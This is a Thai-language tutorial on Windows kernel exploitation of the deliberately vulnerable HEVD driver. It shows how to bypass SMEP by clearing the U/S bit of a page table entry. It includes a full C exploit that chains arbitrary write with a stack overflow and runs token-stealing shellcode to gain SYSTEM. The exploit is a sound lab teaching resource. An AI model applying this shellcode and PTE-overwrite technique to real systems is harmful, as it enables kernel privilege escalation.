---
title: "HEVD: PTE Overwrite"
order: 70
draft: true
description: SMEP ไม่ได้ดูว่า address อยู่ฝั่ง User หรือ Kernel มันดูแค่ bit เดียวใน Page Table แล้วถ้าเราแก้ bit นั้นได้ล่ะ
credit:
  title: HackSys Extreme Vulnerable Driver
  url: https://github.com/hacksysteam/HackSysExtremeVulnerableDriver
  author: HackSys Team
cover: /images/pwnbook/windows/kernel-stack-based/hevd-pte-overwrite/cover.png
downloads:
  - name: win-hevd-pte-overwrite.zip
    url: /downloads/pwnbook/windows/win-hevd-pte-overwrite.zip
author:
  name: Vicxyle
  url: https://github.com/accuratelyzVicxyle
---

> โจทย์ในบทนี้มาจาก [HackSys Extreme Vulnerable Driver (HEVD)](https://github.com/hacksysteam/HackSysExtremeVulnerableDriver) ของ [HackSys Team](https://hacksys.io/) ครับ

# บทนำ

ในบท [Stack Buffer Overflow](/pwnbook/windows/kernel-stack-based/hevd-stack-buffer-overflow/) เราผ่าน `SMEP` ด้วยการใช้ `ROP` ปิด bit ที่ 20 ของ `CR4` ซึ่งได้ผล แต่มีข้อเสียอยู่ 2 อย่างครับ

- ต้องหา gadget `mov cr4, rcx` และ ต้องคืนค่า `CR4` ให้ทันก่อน `PatchGuard` มาเจอ
- เป็นการปิด `SMEP` **ทั้ง CPU** ซึ่งเสียงดังมาก

บทนี้เราจะถามคำถามที่ลึกลงไปอีกชั้นครับ

> 🤔 "`SMEP` รู้ได้ยังไงว่า page ไหนเป็นของ User ?"

มันไม่ได้ดูจาก address ครับ ไม่ได้คิดว่า "เลขน้อย ๆ = User" มันดูจาก **bit เดียว** ในตารางที่ชื่อ `Page Table` และ ตารางนั้นก็เป็นแค่ memory ธรรมดาใน `Kernel` ที่ Arbitrary Write เขียนถึง

----
# Virtual Address ถูกแปลยังไง

address ทุกตัวที่เราเห็นมาตลอดคือ **`Virtual Address`** ครับ CPU ต้องแปลมันเป็นตำแหน่งจริงใน RAM (`Physical Address`) ทุกครั้งที่ใช้ โดยเดินผ่านตาราง 4 ชั้น

```flow title="48 bit ของ Virtual Address"
bit 47-39 | index ในตารางชั้นที่ 1 (`PML4`) | 9 bit
bit 38-30 | index ในตารางชั้นที่ 2 (`PDPT`) | 9 bit
bit 29-21 | index ในตารางชั้นที่ 3 (`PD`) | 9 bit
bit 20-12 | index ในตารางชั้นที่ 4 (`PT`) | 9 bit → ได้ `PTE`
+ bit 11-0 | offset ใน page | 12 bit (page ละ `0x1000` byte)
```

ช่องในตารางชั้นสุดท้ายเรียกว่า **`PTE`** (`Page Table Entry`) ครับ page ขนาด `0x1000` byte 1 page มี `PTE` 1 ตัว ขนาด 8 byte ข้างในเก็บ 2 อย่าง: page นี้อยู่ตรงไหนของ RAM และ **ใครทำอะไรกับมันได้บ้าง**

| bit | ชื่อ | ถ้าเป็น 1 |
|:---|:---|:---|
| 0 | `P` (Present) | page นี้มีอยู่จริงใน RAM |
| 1 | `R/W` | เขียนได้ |
| **2** | **`U/S`** | **User เข้าถึงได้** (ถ้าเป็น 0 คือของ `Kernel` เท่านั้น) |
| 5 | `A` (Accessed) | เคยถูกใช้แล้ว |
| 6 | `D` (Dirty) | เคยถูกเขียนแล้ว |
| 12 ขึ้นไป | `PFN` | เลข page ใน RAM |
| 63 | `NX` | **รันไม่ได้** |

`DEP` ที่เรารู้จักคือ bit 63 ครับ และ `SMEP` คือกฎที่ว่า **"ถ้า CPU อยู่ใน `Ring 0` ห้ามรัน page ที่ bit 2 เป็น 1"**

ใน `WinDbg` มีคำสั่ง `!pte` ที่แกะให้ดูครับ

```text title="WinDbg" {3,4}
lkd> !pte 0
                                           VA 0000000000000000
PXE at FFFFF97CBE5F2000    PPE at FFFFF97CBE400000    PDE at FFFFF97C80000000    PTE at FFFFF90000000000
contains 8A0000003FE37867  contains 0A00000004238867  contains 0000000000000000
pfn 3fe37     ---DA--UW-V  pfn 4238      ---DA--UWEV  contains 0000000000000000
```

ตัวอักษร `---DA--UWEV` คือ bit ที่เปิดอยู่ครับ `U` = User `W` = เขียนได้ `E` = รันได้ `V` = Valid (Present) ถ้าเป็น page ของ `Kernel` ตรง `U` จะเป็น `K` แทน

# PTE อยู่ที่ไหน

Windows วางตารางทั้งหมดไว้ใน `Virtual Address` ช่วงหนึ่งของ `Kernel` เรียงต่อกันเป็น array ยาว ๆ ครับ เพราะฉะนั้นแล้วถ้ารู้ว่า array เริ่มตรงไหน ก็คำนวณหา `PTE` ของ address ไหนก็ได้

`Kernel` เองก็ต้องทำแบบนี้ และ มี function เล็ก ๆ ตัวหนึ่งไว้คำนวณ

```asm title="WinDbg : nt!MiGetPteAddress" {2,3,4,5,6}
nt!MiGetPteAddress:
    shr     rcx,9
    mov     rax,7FFFFFFFF8h
    and     rcx,rax
    mov     rax,0FFFFF90000000000h
    add     rax,rcx
    ret
```

แปลเป็นสูตรได้ว่า

```c
PTE = 0xFFFFF90000000000 + ((address >> 9) & 0x7FFFFFFFF8)
```

`>> 9` มาจากไหน ? page ละ `0x1000` byte (`>> 12`) และ `PTE` ตัวละ 8 byte (`<< 3`) รวมกันก็คือ `>> 9` พอดีครับ

ลองเทียบกับ `!pte 0` ด้านบน: address `0` → `PTE at FFFFF90000000000` ตรงกับค่าคงที่ในโค้ดเป๊ะ

> [!IMPORTANT] ค่านี้ถูกสุ่ม
> `0xFFFFF90000000000` **เปลี่ยนทุกครั้งที่ boot** ครับ (ตั้งแต่ Windows 10 รุ่น `1607`) เราเลย hardcode ไม่ได้ แต่สังเกตว่าค่านี้ถูก **เขียนอยู่ในโค้ดของ `MiGetPteAddress` เอง** ที่ offset `0x13` จากต้น function เพราะฉะนั้นแล้วถ้าเรามี `read64` ก็แค่ไปอ่านตรงนั้น
> ```text
> lkd> dq nt!MiGetPteAddress+13 L1
> fffff802`614bc767  fffff900`00000000
> ```

# แผน

เราต้องใช้บัค 2 ตัวของ `HEVD` ร่วมกันครับ

| บัค | ใช้ทำอะไร |
|:---|:---|
| [Arbitrary Write](/pwnbook/windows/kernel-data-only/hevd-arbitrary-write/) (`0x22200B`) | `read64` หาฐานของ `PTE` และ `write64` แก้ bit `U/S` |
| [Stack Buffer Overflow](/pwnbook/windows/kernel-stack-based/hevd-stack-buffer-overflow/) (`0x222003`) | คุม `RIP` ให้ไปที่ shellcode |

```memory
id: pte-flip
title: PTE ของ page ที่มี shellcode
caption: shellcode อยู่ใน page ของเรา 12 bit ล่างของ `PTE` คือ `0x867` = `P`, `R/W`, `U/S`, `A`, `D` และ bit 11
[PTE (12 bit ล่าง)]
bit 0 P | 1 | page มีอยู่จริง
bit 1 R/W | 1 | เขียนได้
bit 2 U/S | 1 | ของ User
bit 63 NX | 0 | รันได้
[CPU]
SMEP | ห้าม Ring 0 รัน page ที่ U/S = 1 |
--- ถ้าคุม `RIP` มาที่ page นี้ตอนนี้ `SMEP` จะเห็น `U/S` = 1 แล้วจอฟ้า `0xFC` เหมือนที่เคยเจอ
bit 2 U/S #red
SMEP #red
--- `write64` ลง `PTE` ด้วยค่าเดิมที่ปิด bit 2 (`0x867` → `0x863`)
bit 2 U/S = 0 | ของ Kernel #gold
--- คราวนี้ `SMEP` เห็นว่าเป็น page ของ `Kernel` ไม่มีอะไรผิดกฎ shellcode รันได้ โดยที่ `CR4` ไม่ถูกแตะเลย
SMEP = ผ่าน #green
bit 63 NX #green
```

# Exploit

เทียบกับ exploit ของบท Stack Buffer Overflow สิ่งที่หายไปคือ `ROP` chain ทั้งชุดครับ `Return Address` ชี้ไปที่ shellcode ตรง ๆ ได้เลย

```payload title="payload ของ Stack Buffer Overflow"
mark: 0x818 = Return Address
"A" * 0x818 | ถมจนถึง Return Address #dim
p64(shellcode) | address ใน User space ตรง ๆ ไม่มี gadget #red
```

ท้าย shellcode ก็ง่ายลงด้วย ไม่ต้องคืนค่า `CR4` แล้ว เหลือแค่ขยับ `rsp` ข้ามส่วนที่เราทับพังไป (`0x28` byte) แล้ว `ret` กลับเข้า `IrpDeviceIoCtlHandler`

```c title="exploit.c" collapse={18-34} {67,68,74,81,86}
// exploit.c : HEVD Arbitrary Write (แก้ PTE) + Stack Buffer Overflow (Windows Server 2022 build 20348)
#include <stdio.h>
#include <stdlib.h>
#include <string.h>
#include <windows.h>
#include <psapi.h>

#define IOCTL_STACK_OVERFLOW  0x222003
#define IOCTL_ARBITRARY_WRITE 0x22200B

#define MI_GET_PTE_ADDRESS 0x2a4754     // nt!MiGetPteAddress
#define PTE_USER           (1ULL << 2)  // bit U/S

typedef unsigned long long u64;
typedef struct { u64 *What; u64 *Where; } WRITE_WHAT_WHERE;

unsigned char shellcode[] = {
    0x65, 0x48, 0x8b, 0x04, 0x25, 0x88, 0x01, 0x00, 0x00,   // mov rax, gs:[0x188]      ; _KTHREAD
    0x48, 0x8b, 0x80, 0xb8, 0x00, 0x00, 0x00,               // mov rax, [rax+0xb8]      ; _EPROCESS ของเรา
    0x49, 0x89, 0xc0,                                       // mov r8, rax
    0x48, 0x8b, 0x80, 0x48, 0x04, 0x00, 0x00,               // mov rax, [rax+0x448]     ; ActiveProcessLinks
    0x48, 0x2d, 0x48, 0x04, 0x00, 0x00,                     // sub rax, 0x448
    0x48, 0x83, 0xb8, 0x40, 0x04, 0x00, 0x00, 0x04,         // cmp qword [rax+0x440], 4 ; PID 4 ?
    0x75, 0xe9,                                             // jne -> วนต่อ
    0x48, 0x8b, 0x88, 0xb8, 0x04, 0x00, 0x00,               // mov rcx, [rax+0x4b8]     ; Token ของ System
    0x80, 0xe1, 0xf0,                                       // and cl, 0xf0
    0x49, 0x89, 0x88, 0xb8, 0x04, 0x00, 0x00,               // mov [r8+0x4b8], rcx      ; ใส่ให้ Process เรา
    0x4d, 0x31, 0xe4,                                       // xor r12, r12             ; --- เก็บกวาด ---
    0x4d, 0x31, 0xff,                                       // xor r15, r15
    0xbb, 0x03, 0x00, 0x00, 0x00,                           // mov ebx, 3
    0xbf, 0x4d, 0x00, 0x00, 0x00,                           // mov edi, 0x4d
    0x31, 0xc0,                                             // xor eax, eax             ; STATUS_SUCCESS
    0x48, 0x83, 0xc4, 0x28,                                 // add rsp, 0x28
    0xc3                                                    // ret                      ; กลับ IrpDeviceIoCtlHandler
};

HANDLE hevd;

void www(u64 *what, u64 *where) {
    WRITE_WHAT_WHERE req = { what, where };
    DWORD ret;
    DeviceIoControl(hevd, IOCTL_ARBITRARY_WRITE, &req, sizeof(req), NULL, 0, &ret, NULL);
}
u64  read64(u64 addr)             { u64 value = 0; www((u64 *)addr, &value); return value; }
void write64(u64 addr, u64 value) { www(&value, (u64 *)addr); }

int main(int argc, char **argv) {
    LPVOID drivers[1024];
    DWORD  needed, ret;
    static char buf[0x818 + 8];

    hevd = CreateFileA("\\\\.\\HackSysExtremeVulnerableDriver",
                       GENERIC_READ | GENERIC_WRITE, 0, NULL,
                       OPEN_EXISTING, 0, NULL);
    if (hevd == INVALID_HANDLE_VALUE) { puts("[-] open failed"); return 1; }

    EnumDeviceDrivers(drivers, sizeof(drivers), &needed);
    u64 nt = (u64)drivers[0];
    printf("[+] nt base   = %llx\n", nt);

    // [1] shellcode ใน page ของเราเอง (ต้องเขียนลงไปก่อน page ถึงจะมี PTE จริง)
    char *sc = VirtualAlloc(NULL, 0x1000, MEM_COMMIT | MEM_RESERVE, PAGE_EXECUTE_READWRITE);
    memcpy(sc, shellcode, sizeof(shellcode));
    printf("[+] shellcode = %p\n", sc);

    // [2] ตาราง PTE อยู่ที่ไหน : อ่านจากค่าคงที่ใน nt!MiGetPteAddress
    u64 pte_base = read64(nt + MI_GET_PTE_ADDRESS + 0x13);
    u64 pte      = pte_base + (((u64)sc >> 9) & 0x7FFFFFFFF8);
    u64 value    = read64(pte);
    printf("[+] PTE base  = %llx\n", pte_base);
    printf("[+] PTE       = %llx -> %llx\n", pte, value);

    // [3] ปิด bit U/S : page นี้กลายเป็นของ Kernel
    write64(pte, value & ~PTE_USER);
    printf("[+] new PTE   = %llx\n", read64(pte));
    if (argc > 1 && !strcmp(argv[1], "dry")) { write64(pte, value); return 0; }
    Sleep(500);                                     // รอให้ TLB ลืมค่าเก่า

    // [4] Stack Buffer Overflow : Return Address = shellcode ตรง ๆ ไม่มี ROP
    memset(buf, 'A', 0x818);
    *(u64 *)(buf + 0x818) = (u64)sc;
    puts("[+] sending payload");
    DeviceIoControl(hevd, IOCTL_STACK_OVERFLOW, buf, sizeof(buf), NULL, 0, &ret, NULL);

    // [5] คืนค่า PTE แล้วเปิด shell
    write64(pte, value);
    puts("[+] back in user mode");
    system(argc > 1 ? argv[1] : "cmd.exe");
    return 0;
}
```

```text title="Developer Command Prompt"
C:\pwn\hevd> cl exploit.c psapi.lib
```

![system](/images/pwnbook/windows/kernel-stack-based/hevd-pte-overwrite/pte-system.png "PTE เปลี่ยนจาก ...867 เป็น ...863 แล้ว shellcode ก็รันได้")

`PTE` ของ shellcode เปลี่ยนจาก `...867` เป็น `...863` (ต่างกันแค่ bit 2) แล้ว `whoami` ก็ตอบ `nt authority\system` ครับ ผมรัน 7 รอบได้ทั้ง 7 รอบ

มีรายละเอียด 3 จุดในโค้ดที่อยากชี้ครับ

**`[1]` ต้องเขียน shellcode ก่อน** Windows ไม่ได้ให้ RAM จริงตอน `VirtualAlloc` ครับ มันรอจนเราแตะ page นั้นครั้งแรก ถ้าไปอ่าน `PTE` ก่อน `memcpy` จะยังไม่มีอะไรให้แก้

**`Sleep(500)`** CPU ไม่ได้เดินตาราง 4 ชั้นทุกครั้งครับ มันจำผลลัพธ์ไว้ใน cache ชื่อ **`TLB`** และ เราเพิ่งแตะ page นี้ตอน `memcpy` ไปหยก ๆ `TLB` อาจจะยังจำว่า `U/S` = 1 อยู่ ผมเลยรอครู่หนึ่งให้ thread โดนสลับออกแล้วกลับเข้ามาใหม่

**`[5]` คืนค่า `PTE`** ถ้าปล่อยไว้ page นี้จะเป็นของ `Kernel` ไปตลอด พอ Process จบแล้ว Windows มาเก็บกวาด page ที่หน้าตาไม่ตรงกับที่มันจดไว้ อาจจะจอฟ้าได้ครับ

> [!NOTE]
> ผมไม่ได้ทดลองแยกว่าถ้าเอา `Sleep` ออก หรือ ไม่คืนค่า `PTE` แล้วจะเกิดอะไรขึ้นนะครับ 2 บรรทัดนี้ใส่ไว้เพื่อความปลอดภัยตามเหตุผลข้างบน และ `WinDbg` แบบ local (`kd -kl`) ก็แกะ `PTE` ของ Process อื่นให้ดูไม่ได้ ค่าก่อน และ หลังในรูปเลยมาจากที่ exploit อ่านเอง

# เทียบกับ CR4

| | `ROP` ปิด `CR4` | แก้ `PTE` |
|:---|:---|:---|
| ต้องมี | คุม Stack ได้ + gadget `mov cr4` | Arbitrary Read/Write |
| กระทบ | `SMEP` ของทั้ง CPU | page เดียว |
| `PatchGuard` | ต้องคืนค่า `CR4` | ผมไม่เจอปัญหาใน 7 รอบที่ลอง (และ เราคืนค่า `PTE` ทันทีที่กลับมา) |
| ใช้กับ `KVA Shadow` ได้ไหม | ไม่ได้ | ได้ ถ้าแก้ bit `NX` ในตารางชั้นบนด้วย (ผมไม่ได้ทดลอง) |
| ใช้กับ `HVCI` ได้ไหม | ไม่ได้ | **ไม่ได้** hypervisor มีตารางอีกชุดที่เราแก้ไม่ถึง |

แถวสุดท้ายสำคัญครับ ท่านี้ยังเป็นการ **รันโค้ดของเราเองใน `Kernel`** อยู่ดี ถ้าเครื่องเปิด `HVCI` (ดูบท [Windows Kernel Mitigations](/pwnbook/windows/kernel-fundamental/windows-kernel-mitigations/)) ต่อให้แก้ `PTE` ได้ก็รันไม่ได้ และ ทางที่เหลือคือ data-only

> 🤔 "ถ้ามี Arbitrary Read/Write อยู่แล้ว จะรัน shellcode ไปทำไม ?"

ถูกครับ 555 สำหรับ `Token Stealing` เราไม่ต้องใช้ shellcode เลย บท [Arbitrary Write](/pwnbook/windows/kernel-data-only/hevd-arbitrary-write/) ทำไปแล้ว ท่านี้มีประโยชน์เมื่อสิ่งที่อยากทำ **ต้องรันโค้ด** จริง ๆ เช่นเรียก function ของ `Kernel` และ ที่สำคัญกว่าคือ มันทำให้เราเข้าใจว่า `SMEP`, `DEP` และ `KVA Shadow` จริง ๆ แล้วเป็นแค่ bit ในตารางเดียวกัน

# สรุป

- `Virtual Address` ถูกแปลผ่านตาราง 4 ชั้น ช่องสุดท้ายคือ `PTE` ซึ่งเก็บสิทธิ์ของ page
- `SMEP` ดู bit `U/S` (bit 2) ของ `PTE` และ `DEP` ดู bit `NX` (bit 63)
- `PTE` ของ address ใด ๆ คำนวณได้จากฐานของตาราง ซึ่งถูกสุ่มทุก boot แต่อ่านได้จาก `nt!MiGetPteAddress+0x13`
- ปิด bit `U/S` ของ page ที่มี shellcode แล้ว `Ring 0` จะรันมันได้ โดยไม่ต้องมี `ROP` และ ไม่แตะ `CR4`
- ไม่ผ่าน `HVCI`

# อ้างอิง

- [Leveraging Page Table Entries for Windows Kernel Exploitation](https://connormcgarr.github.io/pte-overwrites/) ของ Connor McGarr
- [Taking Windows 10 Kernel Exploitation to the Next Level](https://www.blackhat.com/docs/us-17/wednesday/us-17-Schenk-Taking-Windows-10-Kernel-Exploitation-To-The-Next-Level%E2%80%93Leveraging-Write-What-Where-Vulnerabilities-In-Creators-Update.pdf) ของ Morten Schenk
- [A Deep Dive Analysis of Microsoft's Kernel Virtual Address Shadow Feature](https://www.fortinet.com/blog/threat-research/a-deep-dive-analysis-of-microsoft-s-kernel-virtual-address-shadow-feature)

รายการอ้างอิงในบทนี้ผมตามมาจาก [WinPwn](https://github.com/leesh3288/WinPwn) ของ leesh3288 ซึ่งรวม resource ของ Windows pwn ไว้เยอะมากครับ

ประมาณนี้ครับ!
